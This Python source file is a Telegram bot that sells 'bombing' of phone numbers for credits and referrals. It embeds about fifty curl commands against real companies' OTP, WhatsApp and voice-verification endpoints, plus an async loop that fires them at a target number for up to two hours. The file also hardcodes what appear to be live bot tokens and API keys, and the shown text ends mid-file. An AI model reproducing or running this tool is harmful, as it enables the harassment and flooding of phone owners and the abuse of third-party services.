import time
import asyncio
import aiohttp
import os
import re
import threading
import sqlite3
from datetime import datetime
from http.server import BaseHTTPRequestHandler, HTTPServer
from typing import Dict, List, Optional, Tuple

from telebot import TeleBot, types
from telebot.types import InlineKeyboardMarkup, InlineKeyboardButton

# ==================== CONFIGURATION ====================
BOT_TOKEN = "8854092577:AAH0ZL7mcEhptZsPSyRi_MG1i9ZZvdYz13I"  # <--- CHANGE THIS
API_ID = "26894140"
API_HASH = "b82093cb8409664acde1306ea22991aa"
ADMIN_IDS = [8485798078, 8485798078]
CHANNEL_ID = "@RDXUPDATED"          # public channel username (force-join default)
PRIVATE_CHANNEL_LINK = ""           # e.g. "https://t.me/+AbCdEfGhIjK"  (invite link for private channel)
OWNER_USERNAME = "@itzrdxking"
BRAND_NAME = "⧉ RDX • KING • O N • F I R E ⧉"
DEV_NAME = "@itzrdxking"

DB_NAME = "bomber_bot.db"

# ==================== BOT SETTINGS (DB-backed) ====================
DEFAULT_SETTINGS = {
    "force_join_enabled": "1",       # 1 = force join on, 0 = off
    "force_join_channel": CHANNEL_ID,  # @username for public, or private invite link
    "force_join_is_private": "0",    # 1 = private (uses invite link), 0 = public (@username)
    "maintenance_mode": "0",         # 1 = under maintenance
    "maintenance_msg": "🛠 Bot is under maintenance. Please try again later.",
}


def get_setting(key: str, default: str = "") -> str:
    with _connect() as conn:
        cur = conn.cursor()
        cur.execute('SELECT value FROM settings WHERE key = ?', (key,))
        row = cur.fetchone()
        return row[0] if row else DEFAULT_SETTINGS.get(key, default)


def set_setting(key: str, value: str):
    with _connect() as conn:
        cur = conn.cursor()
        cur.execute('''
            INSERT INTO settings (key, value) VALUES (?, ?)
            ON CONFLICT(key) DO UPDATE SET value = excluded.value
        ''', (key, value))
        conn.commit()


def is_maintenance() -> bool:
    return get_setting("maintenance_mode", "0") == "1"


def is_force_join() -> bool:
    return get_setting("force_join_enabled", "1") == "1"


# ==================== DATABASE ====================
def _connect():
    conn = sqlite3.connect(DB_NAME, timeout=10)
    conn.execute("PRAGMA journal_mode=WAL")
    conn.execute("PRAGMA busy_timeout=5000")
    return conn


def init_db():
    with _connect() as conn:
        cur = conn.cursor()
        cur.execute('''
            CREATE TABLE IF NOT EXISTS users (
                user_id INTEGER PRIMARY KEY,
                username TEXT,
                first_name TEXT,
                last_name TEXT,
                credits INTEGER DEFAULT 2,
                referred_by INTEGER,
                join_date TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
                is_approved BOOLEAN DEFAULT 0,
                total_bombs INTEGER DEFAULT 0,
                last_bomb_time TIMESTAMP
            )
        ''')
        cur.execute('''
            CREATE TABLE IF NOT EXISTS bombs (
                bomb_id INTEGER PRIMARY KEY AUTOINCREMENT,
                user_id INTEGER,
                target_number TEXT,
                start_time TIMESTAMP,
                end_time TIMESTAMP,
                sms_sent INTEGER DEFAULT 0,
                calls_made INTEGER DEFAULT 0,
                whatsapp_sent INTEGER DEFAULT 0,
                is_active BOOLEAN DEFAULT 1,
                FOREIGN KEY (user_id) REFERENCES users (user_id)
            )
        ''')
        cur.execute('''
            CREATE TABLE IF NOT EXISTS referrals (
                referrer_id INTEGER,
                referred_id INTEGER,
                credit_claimed BOOLEAN DEFAULT 0,
                referral_date TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
                PRIMARY KEY (referrer_id, referred_id),
                FOREIGN KEY (referrer_id) REFERENCES users (user_id),
                FOREIGN KEY (referred_id) REFERENCES users (user_id)
            )
        ''')
        # settings table
        cur.execute('''
            CREATE TABLE IF NOT EXISTS settings (
                key TEXT PRIMARY KEY,
                value TEXT
            )
        ''')
        # seed defaults
        for k, v in DEFAULT_SETTINGS.items():
            cur.execute('INSERT OR IGNORE INTO settings (key, value) VALUES (?, ?)', (k, v))
        conn.commit()


def get_user(user_id: int) -> Optional[Tuple]:
    with _connect() as conn:
        cur = conn.cursor()
        cur.execute('SELECT * FROM users WHERE user_id = ?', (user_id,))
        return cur.fetchone()


def create_user(user_id: int, username: str, first_name: str, last_name: str = "",
                referred_by: int = None):
    with _connect() as conn:
        cur = conn.cursor()
        cur.execute('''
            INSERT INTO users (user_id, username, first_name, last_name, referred_by, credits)
            VALUES (?, ?, ?, ?, ?, 2)
            ON CONFLICT(user_id) DO UPDATE SET
                username = excluded.username,
                first_name = excluded.first_name,
                last_name = excluded.last_name
        ''', (user_id, username, first_name, last_name, referred_by))
        conn.commit()


def update_user_credits(user_id: int, credits_change: int):
    with _connect() as conn:
        cur = conn.cursor()
        cur.execute('UPDATE users SET credits = credits + ? WHERE user_id = ?',
                    (credits_change, user_id))
        conn.commit()


def approve_user(user_id: int):
    with _connect() as conn:
        cur = conn.cursor()
        cur.execute('UPDATE users SET is_approved = 1 WHERE user_id = ?', (user_id,))
        conn.commit()


def add_bomb_record(user_id: int, target_number: str) -> int:
    with _connect() as conn:
        cur = conn.cursor()
        cur.execute('INSERT INTO bombs (user_id, target_number, start_time) '
                    'VALUES (?, ?, CURRENT_TIMESTAMP)', (user_id, target_number))
        bomb_id = cur.lastrowid
        cur.execute('''
            UPDATE users SET total_bombs = total_bombs + 1,
                             last_bomb_time = CURRENT_TIMESTAMP
            WHERE user_id = ?
        ''', (user_id,))
        conn.commit()
        return bomb_id


def update_bomb_stats(bomb_id: int, sms: int = 0, calls: int = 0, whatsapp: int = 0):
    with _connect() as conn:
        cur = conn.cursor()
        cur.execute('''
            UPDATE bombs SET sms_sent = sms_sent + ?,
                             calls_made = calls_made + ?,
                             whatsapp_sent = whatsapp_sent + ?
            WHERE bomb_id = ?
        ''', (sms, calls, whatsapp, bomb_id))
        conn.commit()


def end_bomb(bomb_id: int):
    with _connect() as conn:
        cur = conn.cursor()
        cur.execute('UPDATE bombs SET end_time = CURRENT_TIMESTAMP, is_active = 0 '
                    'WHERE bomb_id = ?', (bomb_id,))
        conn.commit()


def add_referral(referrer_id: int, referred_id: int):
    with _connect() as conn:
        cur = conn.cursor()
        cur.execute('INSERT OR IGNORE INTO referrals (referrer_id, referred_id) '
                    'VALUES (?, ?)', (referrer_id, referred_id))
        conn.commit()


def claim_referral_credit(referrer_id: int, referred_id: int) -> bool:
    with _connect() as conn:
        cur = conn.cursor()
        cur.execute('''
            UPDATE referrals SET credit_claimed = 1
            WHERE referrer_id = ? AND referred_id = ? AND credit_claimed = 0
        ''', (referrer_id, referred_id))
        if cur.rowcount != 1:
            return False
        cur.execute('UPDATE users SET credits = credits + 1 WHERE user_id = ?',
                    (referrer_id,))
        conn.commit()
        return True


def get_all_users() -> List[Tuple]:
    with _connect() as conn:
        cur = conn.cursor()
        cur.execute('SELECT user_id, username, first_name, credits FROM users '
                    'ORDER BY join_date DESC')
        return cur.fetchall()


# ==================== API PARSING ====================
RAW_APIS = r"""
# 📱 SMS - Trabol
curl -X GET 'http://www.trabol.com/web/download_mobile_apps?utf8=%E2%9C%93&subscription%5Bphone_number%5D={phone}'
# 📱 SMS - Country Delight
curl -X GET 'https://api.countrydelight.in/api/auth/new_request_otp/?format=json'
# 📱 SMS - Eka Care
curl -X GET 'https://auth.eka.care/auth/resend'
# 📱 SMS - Moglix
curl -X GET 'https://apinew.moglix.com/nodeApi/v1/login/sendOTP'
# 📱 SMS - Planet Fashion
curl -X GET 'https://www.planetfashion.in/login/resendOTP?isAjax=true'
# 📱 SMS - HealthKart
curl -X GET 'https://www.healthkart.com/veronica/user/validate/1/{phone}/signup?plt=1&st=1'
# 📞 Voice - MyJar Call
curl -X GET 'https://prod.myjar.app/v2/api/auth/sendOTP/call?phoneNumber={phone}'
# 📱 SMS - Unacademy
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://unacademy.com/api/v1/user/get_app_link/'
# 📱 SMS - PharmEasy
curl -X POST -H 'Content-Type: application/json' -d '{"contactNumber":"{phone}"}' 'https://pharmeasy.in/api/auth/requestOTP'
# 📱 SMS - Licious
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}","captcha_token":null}' 'https://www.licious.in/api/login/signup'
# 📱 SMS - PayRup
curl -X POST -H 'Content-Type: application/json' -d '{"mobileNumber":"{phone}"}' 'https://api.payrup.com/api/auth/otp/generate'
# 📱 SMS - MediBuddy
curl -X POST -H 'Content-Type: application/json' -d '{"source":"medibuddyInWeb","platform":"medibuddy","phonenumber":"{phone}","flow":"Retail-Login-Home-Flow","idealLoginFlow":false,"advertiserId":"5a6a5f90-6036-L8cf-9ffd-60eacff1f24d","mbUserId":null}' 'https://loginprod.medibuddy.in/unified-login/user/register'
# 📱 SMS - Cashify
curl -X GET -H 'Content-Type: application/json' 'https://www.cashify.in/api/cu01/v1/app-link?mn={phone}'
# 📱 SMS - OkCredit
curl -X GET 'https://web.okcredit.in/api/authn/v1.0/otp:request'
# 📱 SMS - Spencers
curl -X GET 'http://www.spencers.in/genOtp/genOTP.php'
# 📱 SMS - Naaptol
curl -X GET 'https://m.naaptol.com/faces/jsp/ajax/ajax.jsp'
# 📱 SMS - Sulekha
curl -X GET 'https://myaccount.sulekha.com/network/userauthv1.aspx'
# 📱 SMS - Savingo
curl -X POST 'http://www.savingo.in/includes/sms_app_url.php'
# 💬 WhatsApp - KPN Fresh
curl -X POST -H 'x-app-id: 66ef3594-1e51-4e15-87c5-05fc8208a20f' -H 'content-type: application/json; charset=UTF-8' -d '{"notification_channel":"WHATSAPP","phone_number":{"country_code":"+91","number":"{phone}"}}' 'https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=AND&version=3.2.6'
# 💬 WhatsApp - Jockey
curl -X GET 'https://www.jockey.in/apps/jotp/api/login/resend-otp/+91{phone}?whatsapp=true'
# 📱 SMS - Hungama OTP
curl -X POST -H 'Content-Type: application/json' -d '{"mobileNo":"{phone}","countryCode":"+91","appCode":"un","messageId":"1","device":"web"}' 'https://communication.api.hungama.com/v1/communication/otp'
# 📱 SMS - Animall
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}","signupPlatform":"NATIVE_ANDROID"}' 'https://animall.in/zap/auth/login'
# 📱 SMS - Country Delight V2
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}","platform":"Android","mode":"new_user"}' 'https://api.countrydelight.in/api/v1/customer/requestOtp'
# 📱 SMS - Udaan V2
curl -X POST -H 'Content-Type: application/x-www-form-urlencoded;charset=UTF-8' -d 'mobile={phone}' 'https://auth.udaan.com/api/otp/send?client_id=udaan-v2'
# 📞 Voice - MagicBricks Call
curl -X GET 'https://api.magicbricks.com/bricks/verifyOnCall.html?mobile={phone}'
# Tata Capital Voice Call
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}","isOtpViaCallAtLogin":"true"}' 'https://mobapp.tatacapital.com/DLPDelegator/authentication/mobile/v0.1/sendOtpOnVoice'
# Swiggy Call Verification
curl -X POST -H 'Content-Type: application/json; charset=utf-8' -d '{"mobile":"{phone}"}' 'https://profile.swiggy.com/api/v3/app/request_call_verification'
# Myntra Voice Call
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://www.myntra.com/gw/mobile-auth/voice-otp'
# Byjus SMS
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://api.byjus.com/v2/otp/send'
# Lending Plate
curl -X POST -H 'Content-Type: application/x-www-form-urlencoded; charset=UTF-8' -d 'mobiles={phone}&resend=Resend' 'https://lendingplate.com/api.php'
# GoKwik
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}","country":"in"}' 'https://gkx.gokwik.co/v3/gkstrict/auth/otp/send'
# Univest
curl -X GET 'https://api.univest.in/api/auth/send-otp?type=web4&countryCode=91&contactNumber={phone}'
# Smytten
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}","email":"test@example.com"}' 'https://route.smytten.com/discover_user/NewDeviceDetails/addNewOtpCode'
# ServeTel
curl -X POST -H 'Content-Type: application/x-www-form-urlencoded; charset=utf-8' -d 'mobile_number={phone}' 'https://api.servetel.in/v1/auth/otp'
# Tata Capital Business
curl -X POST -H 'Content-Type: application/json' -d '{"mobileNumber":"{phone}","deviceOs":"Android","sourceName":"MitayeFaasleWebsite"}' 'https://businessloan.tatacapital.com/CLIPServices/otp/services/generateOtp'
# Housing.com
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}","country_url_name":"in"}' 'https://login.housing.com/api/v2/send-otp'
# Entri
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://entri.app/api/v3/users/check-phone/'
# A23 Games
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}","device_id":"android123","model":"Google,Android SDK built for x86,10"}' 'https://pfapi.a23games.in/a23user/signup_by_mobile_otp/v2'
# BigCash
curl -X GET -H 'Referer: https://www.bigcash.live/games/poker' 'https://www.bigcash.live/sendsms.php?mobile={phone}&ip=192.168.1.1'
# WorkIndia
curl -X GET 'https://api.workindia.in/api/candidate/profile/login/verify-number/?mobile_no={phone}&version_number=623'
# MamaEarth
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://auth.mamaearth.in/v1/auth/initiate-signup'
# Wellness Forever
curl -X POST -H 'Content-Type: application/x-www-form-urlencoded' -d 'method=firstRegisterApi&data={"customerMobile":"{phone}","generateOtp":"true"}' 'https://paalam.wellnessforever.in/crm/v2/firstRegisterCustomer'
# Swipe
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}","resend":true}' 'https://app.getswipe.in/api/user/mobile_login'
# AstroSage
curl -X GET 'https://vartaapi.astrosage.com/sdk/registerAS?operation_name=signup&countrycode=91&pkgname=com.ojassoft.astrosage&appversion=23.7&lang=en&deviceid=android123&regsource=AK_Varta%20user%20app&key=-787506999&phoneno={phone}'
# PenPencil
curl -X POST -H 'content-type: application/json; charset=utf-8' -d '{"organizationId":"5eb393ee95fab7468a79d189","mobile":"{phone}"}' 'https://api.penpencil.co/v1/users/resend-otp?smsType=1'
# NoBroker
curl -X POST -H 'Content-Type: application/x-www-form-urlencoded' -H 'origin: https://www.nobroker.in' -H 'referer: https://www.nobroker.in/' -H 'User-Agent: Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Mobile Safari/537.36' -d 'phone={phone}&countryCode=IN' 'https://www.nobroker.in/api/v3/account/otp/send'
# KPN Fresh WEB
curl -X POST -H 'content-type: application/json' -H 'x-app-id: d7547338-c70e-4130-82e3-1af74eda6797' -H 'user-agent: Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Mobile Safari/537.36' -H 'origin: https://www.kpnfresh.com' -H 'referer: https://www.kpnfresh.com/' -d '{"phone_number":{"number":"{phone}","country_code":"+91"}}' 'https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=WEB&version=1.0.0'
"""


def parse_curl_apis(raw_text: str) -> List[Dict]:
    apis = []
    lines = raw_text.strip().splitlines()
    i = 0
    while i < len(lines):
        line = lines[i].strip()
        if line.startswith('#'):
            name = line[1:].strip()
            i += 1
            curl_parts = []
            while i < len(lines) and not lines[i].strip().startswith('#'):
                cleaned = lines[i].strip()
                if cleaned:
                    curl_parts.append(cleaned)
                i += 1
            if not curl_parts:
                continue
            curl_cmd = ' '.join(curl_parts)

            method = 'GET'
            parts = curl_cmd.split()
            for idx, part in enumerate(parts):
                if part == '-X' and idx + 1 < len(parts):
                    method = parts[idx + 1].upper()
                    break

            all_urls = re.findall(r"https?://[^\s\"'<>]+", curl_cmd)
            url = all_urls[-1] if all_urls else ""
            if not url:
                continue

            headers = {}
            for key, value in re.findall(r"-H '([^:]+):\s*([^']+)'", curl_cmd):
                headers[key.strip()] = value.strip()
            for key, value in re.findall(r'-H "([^:]+):\s*([^"]+)"', curl_cmd):
                headers[key.strip()] = value.strip()

            data = None
            dm = re.search(r"-d '([^']+)'", curl_cmd)
            if dm:
                data = dm.group(1)
            else:
                dm = re.search(r'-d "([^"]+)"', curl_cmd)
                if dm:
                    data = dm.group(1)

            category = 'sms'
            name_lower = name.lower()
            if 'voice' in name_lower or 'call' in name_lower:
                category = 'voice'
            elif 'whatsapp' in name_lower:
                category = 'whatsapp'

            apis.append({
                'name': name, 'url': url, 'method': method,
                'headers': headers, 'data': data, 'category': category,
            })
        else:
            i += 1
    return apis


parsed_apis = parse_curl_apis(RAW_APIS)
SMS_APIS = [a for a in parsed_apis if a['category'] == 'sms']
VOICE_APIS = [a for a in parsed_apis if a['category'] == 'voice']
WHATSAPP_APIS = [a for a in parsed_apis if a['category'] == 'whatsapp']
ALL_APIS = parsed_apis


# ==================== BOMBER ====================
class SMSBomber:
    def __init__(self):
        self.active_bombs = {}
        self.stats_lock = threading.Lock()
        self.stop_events = {}
        self.bomb_modes = {}

    async def send_request(self, session: aiohttp.ClientSession, api: Dict, phone: str):
        api_name = api.get("name", "Unknown")
        try:
            url = api["url"].replace("{phone}", phone) if "{phone}" in api["url"] else api["url"]
            data = None
            if api["data"]:
                data = api["data"].replace("{phone}", phone) if "{phone}" in api["data"] else api["data"]
            headers = api.get("headers", {})
            timeout_obj = aiohttp.ClientTimeout(total=15)

            if api["method"] == "GET":
                async with session.get(url, headers=headers, timeout=timeout_obj) as resp:
                    ts = datetime.now().strftime("%H:%M:%S")
                    icon = "✅" if resp.status < 400 else "❌"
                    print(f"[{ts}] {icon} {api['method']} {api_name} → {resp.status}")
                    return resp.status
            else:
                async with session.post(url, data=data, headers=headers, timeout=timeout_obj) as resp:
                    ts = datetime.now().strftime("%H:%M:%S")
                    icon = "✅" if resp.status < 400 else "❌"
                    print(f"[{ts}] {icon} {api['method']} {api_name} → {resp.status}")
                    return resp.status
        except Exception as e:
            ts = datetime.now().strftime("%H:%M:%S")
            print(f"[{ts}] 🔴 {api.get('method', '?')} {api_name} → FAILED ({type(e).__name__})")
            return None

    async def _bomb_voice(self, session, apis, phone, bomb_id, stop_event, start_time):
        max_duration = 7200
        while not stop_event.is_set() and (time.time() - start_time) < max_duration:
            try:
                tasks = [self.send_request(session, api, phone) for api in apis]
                if tasks:
                    results = await asyncio.gather(*tasks, return_exceptions=True)
                    successful = sum(1 for r in results if isinstance(r, int) and r < 400)
                    if successful > 0:
                        with self.stats_lock:
                            update_bomb_stats(bomb_id, calls=successful)
                await asyncio.sleep(0)
            except Exception:
                continue

    async def _bomb_messages(self, session, sms_apis, wa_apis, phone, bomb_id, stop_event, start_time):
        total_sms = len(sms_apis)
        total_wa = len(wa_apis)
        total_msg = total_sms + total_wa
        max_duration = 7200
        while not stop_event.is_set() and (time.time() - start_time) < max_duration:
            try:
                tasks = [self.send_request(session, api, phone) for api in sms_apis]
                tasks += [self.send_request(session, api, phone) for api in wa_apis]
                if tasks:
                    results = await asyncio.gather(*tasks, return_exceptions=True)
                    successful = sum(1 for r in results if isinstance(r, int) and r < 400)
                    if successful > 0 and total_msg > 0:
                        sms_count = int(successful * (total_sms / total_msg)) if total_sms else 0
                        wa_count = successful - sms_count
                        with self.stats_lock:
                            update_bomb_stats(bomb_id, sms=sms_count, whatsapp=wa_count)
                await asyncio.sleep(0.5)
            except Exception:
                continue

    async def bomb_number(self, phone: str, bomb_id: int, user_id: int, mode: str = 'all'):
        stop_event = threading.Event()
        self.stop_events[user_id] = stop_event

        mode_apis = {
            'all':      {'sms': SMS_APIS,      'whatsapp': WHATSAPP_APIS, 'voice': VOICE_APIS},
            'sms':      {'sms': SMS_APIS,      'whatsapp': [],            'voice': []},
            'whatsapp': {'sms': [],            'whatsapp': WHATSAPP_APIS, 'voice': []},
            'voice':    {'sms': [],            'whatsapp': [],            'voice': VOICE_APIS},
        }
        selected = mode_apis.get(mode, mode_apis['all'])

        connector = aiohttp.TCPConnector(limit=0, limit_per_host=0)
        async with aiohttp.ClientSession(connector=connector) as session:
            tasks = []
            start_time = time.time()
            if selected['voice']:
                tasks.append(self._bomb_voice(session, selected['voice'], phone,
                                              bomb_id, stop_event, start_time))
            if selected['sms'] or selected['whatsapp']:
                tasks.append(self._bomb_messages(session, selected['sms'],
                                                 selected['whatsapp'], phone,
                                                 bomb_id, stop_event, start_time))
            if tasks:
                await asyncio.gather(*tasks)

        if user_id in self.stop_events:
            del self.stop_events[user_id]
        end_bomb(bomb_id)


# ==================== HEALTH SERVER ====================
def start_health_server():
    port = int(os.environ.get("PORT", 10000))

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self):
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"OK")

        def log_message(self, *args):
            pass

    def run():
        try:
            HTTPServer(("0.0.0.0", port), Handler).serve_forever()
        except Exception as e:
            print(f"⚠️ health server failed on port {port}: {e}")

    threading.Thread(target=run, daemon=True).start()
    print(f"✅ Health server listening on 0.0.0.0:{port}")


# ==================== TELEGRAM BOT ====================
bot = TeleBot(BOT_TOKEN)
bomber = SMSBomber()

active_sessions = {}
bomb_modes = {}


def get_join_channel_target():
    """Returns (chat_identifier, is_private, display_string)."""
    ch = get_setting("force_join_channel", CHANNEL_ID)
    is_private = get_setting("force_join_is_private", "0") == "1"
    return ch, is_private, ch


def check_channel_membership(user_id: int) -> bool:
    """Check membership. Returns True if user is in channel OR force-join is disabled."""
    if not is_force_join():
        return True

    ch, is_private, _ = get_join_channel_target()
    try:
        # For private channels, we need the numeric chat id or invite link;
        # get_chat_member works with invite link only if bot is in the channel.
        # Simplest: use the channel identifier as-is (works for @username and -100... ids).
        member = bot.get_chat_member(ch, user_id)
        return member.status in ('member', 'administrator', 'creator')
    except Exception as e:
        print(f"membership check failed for {user_id} on {ch}: {e}")
        return False


def build_join_keyboard():
    ch, is_private, _ = get_join_channel_target()
    kb = InlineKeyboardMarkup(row_width=1)
    if is_private:
        # ch is a full invite link e.g. https://t.me/+xxxx
        kb.add(InlineKeyboardButton("📢 Join Private Channel", url=ch, style="primary"))
    else:
        # ch is @username
        kb.add(InlineKeyboardButton("📢 Join Channel", url=f"https://t.me/{ch.lstrip('@')}", style="primary"))
    kb.add(InlineKeyboardButton("✅ I've Joined", callback_data="check_membership", style="success"))
    return kb


def format_time(seconds: int) -> str:
    h = seconds // 3600
    m = (seconds % 3600) // 60
    s = seconds % 60
    return f"{h:02d}:{m:02d}:{s:02d}"


def create_progress_bar(percentage: int, length: int = 10) -> str:
    filled = int(length * percentage / 100)
    empty = length - filled
    return "🟩" * filled + "⬜" * empty


def get_user_stats(user_id: int) -> Optional[Dict]:
    user = get_user(user_id)
    if not user:
        return None
    with _connect() as conn:
        cur = conn.cursor()
        cur.execute('SELECT COUNT(*) FROM bombs WHERE user_id = ?', (user_id,))
        total_bombs = cur.fetchone()[0]
        cur.execute('SELECT COUNT(*) FROM referrals WHERE referrer_id = ? AND credit_claimed = 1', (user_id,))
        successful_refs = cur.fetchone()[0]
        cur.execute('SELECT COUNT(*) FROM referrals WHERE referrer_id = ? AND credit_claimed = 0', (user_id,))
        pending_refs = cur.fetchone()[0]
        cur.execute('SELECT COALESCE(SUM(sms_sent), 0) FROM bombs WHERE user_id = ?', (user_id,))
        total_sms = cur.fetchone()[0]
        cur.execute('SELECT COALESCE(SUM(calls_made), 0) FROM bombs WHERE user_id = ?', (user_id,))
        total_calls = cur.fetchone()[0]
        cur.execute('SELECT COALESCE(SUM(whatsapp_sent), 0) FROM bombs WHERE user_id = ?', (user_id,))
        total_whatsapp = cur.fetchone()[0]
    return {
        'credits': user[4], 'total_bombs': total_bombs,
        'successful_refs': successful_refs, 'pending_refs': pending_refs,
        'join_date': user[6], 'total_sms': total_sms,
        'total_calls': total_calls, 'total_whatsapp': total_whatsapp,
    }


def get_referral_link(user_id: int) -> str:
    bot_username = bot.get_me().username
    return f"https://t.me/{bot_username}?start=ref{user_id}"


# ==================== MAINTENANCE / JOIN GATE ====================
def gate_check(message_or_call, user_id: int) -> bool:
    """
    Returns True if user can proceed.
    Handles maintenance mode + force join.
    Sends appropriate message and returns False if blocked.
    """
    # Maintenance (admins bypass)
    if is_maintenance() and user_id not in ADMIN_IDS:
        msg = get_setting("maintenance_msg", DEFAULT_SETTINGS["maintenance_msg"])
        try:
            if hasattr(message_or_call, "message"):
                bot.send_message(message_or_call.message.chat.id, msg)
            else:
                bot.send_message(message_or_call.chat.id, msg)
        except Exception:
            pass
        return False

    # Force join
    if is_force_join() and user_id not in ADMIN_IDS and not check_channel_membership(user_id):
        text = (
            f"👋 Welcome to {BRAND_NAME}!\n\n"
            f"📢 To use this bot, please join our channel first.\n\n"
            f"After joining, click 'I've Joined' button below.\n\n"
            f"👨‍💻 Developer: {DEV_NAME}"
        )
        kb = build_join_keyboard()
        try:
            if hasattr(message_or_call, "message"):
                bot.send_message(message_or_call.message.chat.id, text, reply_markup=kb)
            else:
                bot.send_message(message_or_call.chat.id, text, reply_markup=kb)
        except Exception:
            pass
        return False

    return True


# ==================== /start ====================
@bot.message_handler(commands=['start'])
def handle_start(message):
    user_id = message.from_user.id
    username = message.from_user.username or ""
    first_name = message.from_user.first_name or ""
    last_name = message.from_user.last_name or ""

    referred_by = None
    if len(message.text.split()) > 1 and message.text.split()[1].startswith('ref'):
        try:
            referred_by = int(message.text.split()[1][3:])
            if referred_by != user_id and get_user(referred_by):
                add_referral(referred_by, user_id)
        except (ValueError, IndexError):
            pass

    create_user(user_id, username, first_name, last_name, referred_by)

    # Gate: maintenance OR force join
    if not gate_check(message, user_id):
        # still notify admin about new user (only if not maintenance)
        if not is_maintenance():
            for admin_id in ADMIN_IDS:
                try:
                    bot.send_message(
                        admin_id,
                        f"🆕 New user started bot:\n"
                        f"👤 Name: {first_name} {last_name}\n"
                        f"📱 Username: @{username}\n"
                        f"🆔 ID: `{user_id}`\n"
                        f"⏰ Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}",
                    )
                except Exception:
                    pass
        return

    approve_user(user_id)
    show_main_menu(message)


@bot.callback_query_handler(func=lambda call: call.data == "check_membership")
def handle_membership_check(call):
    user_id = call.from_user.id
    if is_force_join() and not check_channel_membership(user_id):
        bot.answer_callback_query(call.id, "❌ Please join the channel first!")
        return
    approve_user(user_id)
    bot.answer_callback_query(call.id, "✅ Verified! Welcome!")
    try:
        bot.delete_message(call.message.chat.id, call.message.message_id)
    except Exception:
        pass
    show_main_menu(call.message)


def show_main_menu(message):
    user_id = message.from_user.id
    user = get_user(user_id)
    if not user or not user[7]:
        handle_start(message)
        return

    keyboard = InlineKeyboardMarkup(row_width=2)
    keyboard.add(
        InlineKeyboardButton("💣 Start Bombing", callback_data="start_bombing", style="danger"),
        InlineKeyboardButton("🛑 Stop Bombing", callback_data="stop_bombing", style="danger"),
    )
    keyboard.add(
        InlineKeyboardButton("📊 Profile", callback_data="profile", style="primary"),
        InlineKeyboardButton("📈 Referral", callback_data="referral", style="primary"),
    )
    keyboard.add(
        InlineKeyboardButton("🆘 Help", callback_data="help", style="success"),
        InlineKeyboardButton("📞 Contact Admin", callback_data="contact_admin", style="success"),
    )
    keyboard.add(InlineKeyboardButton("🏆 Leaderboard", callback_data="leaderboard", style="success"))
    if user_id in ADMIN_IDS:
        keyboard.add(InlineKeyboardButton("👑 Admin Panel", callback_data="admin_panel", style="danger"))

    active_count = sum(1 for s in active_sessions.values() if s.get('is_active'))

    gate_status = ""
    if user_id in ADMIN_IDS:
        gate_status = (
            f"\n🛠 *Admin Quick Status:*\n"
            f"• Force Join: {'🟢 ON' if is_force_join() else '🔴 OFF'}\n"
            f"• Maintenance: {'🟢 ON' if is_maintenance() else '🔴 OFF'}\n"
        )

    bot.send_message(
        message.chat.id,
        f"🔥 {BRAND_NAME} 🚀\n\n"
        f"👤 User: {message.from_user.first_name}\n"
        f"🆔 ID: `{user_id}`\n"
        f"💎 Credits: *{user[4]}*\n\n"
        f"*Powerful Features:*\n"
        f"• {len(SMS_APIS)+len(WHATSAPP_APIS)+len(VOICE_APIS)}+ APIs for maximum impact\n"
        f"• Multi-mode: SMS, WhatsApp, Voice\n"
        f"• 2 hours duration\n"
        f"• Real-time tracking\n"
        f"• Active bombs: {active_count}\n"
        f"{gate_status}\n"
        f"*Available Commands:*\n"
        f"• /start - Restart bot\n"
        f"• /profile - Your stats\n"
        f"• /refer - Get referral link\n"
        f"• /credits - Check credits\n"
        f"• /help - Show help\n\n"
        f"👨‍💻 Developer: {DEV_NAME}",
        parse_mode='Markdown', reply_markup=keyboard,
    )


# ==================== BOMBING HANDLERS ====================
@bot.callback_query_handler(func=lambda call: call.data == "start_bombing")
def handle_start_bombing(call):
    user_id = call.from_user.id
    if not gate_check(call, user_id):
        bot.answer_callback_query(call.id, "❌ Blocked.")
        return

    user = get_user(user_id)
    if not user:
        bot.answer_callback_query(call.id, "❌ User not found!")
        return
    if user[4] <= 0:
        bot.answer_callback_query(call.id, "❌ Not enough credits! Use /refer to get more.")
        return

    keyboard = InlineKeyboardMarkup(row_width=2)
    keyboard.add(
        InlineKeyboardButton("💥 All Out", callback_data="mode_all", style="danger"),
        InlineKeyboardButton("📱 SMS Only", callback_data="mode_sms", style="primary"),
        InlineKeyboardButton("💬 WhatsApp Only", callback_data="mode_whatsapp", style="primary"),
        InlineKeyboardButton("📞 Voice Only", callback_data="mode_voice", style="primary"),
    )
    keyboard.add(InlineKeyboardButton("❌ Cancel", callback_data="cancel_bombing", style="danger"))
    bot.send_message(
        call.message.chat.id,
        f"⚙️ *Select Bombing Mode* — {BRAND_NAME}\n\n"
        "• All Out: SMS + WhatsApp + Voice\n"
        "• SMS Only: SMS APIs\n"
        "• WhatsApp Only: WhatsApp APIs\n"
        "• Voice Only: Voice call APIs\n\n"
        "Choose wisely, credit will be deducted once started.",
        parse_mode='Markdown', reply_markup=keyboard,
    )
    bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda call: call.data.startswith("mode_"))
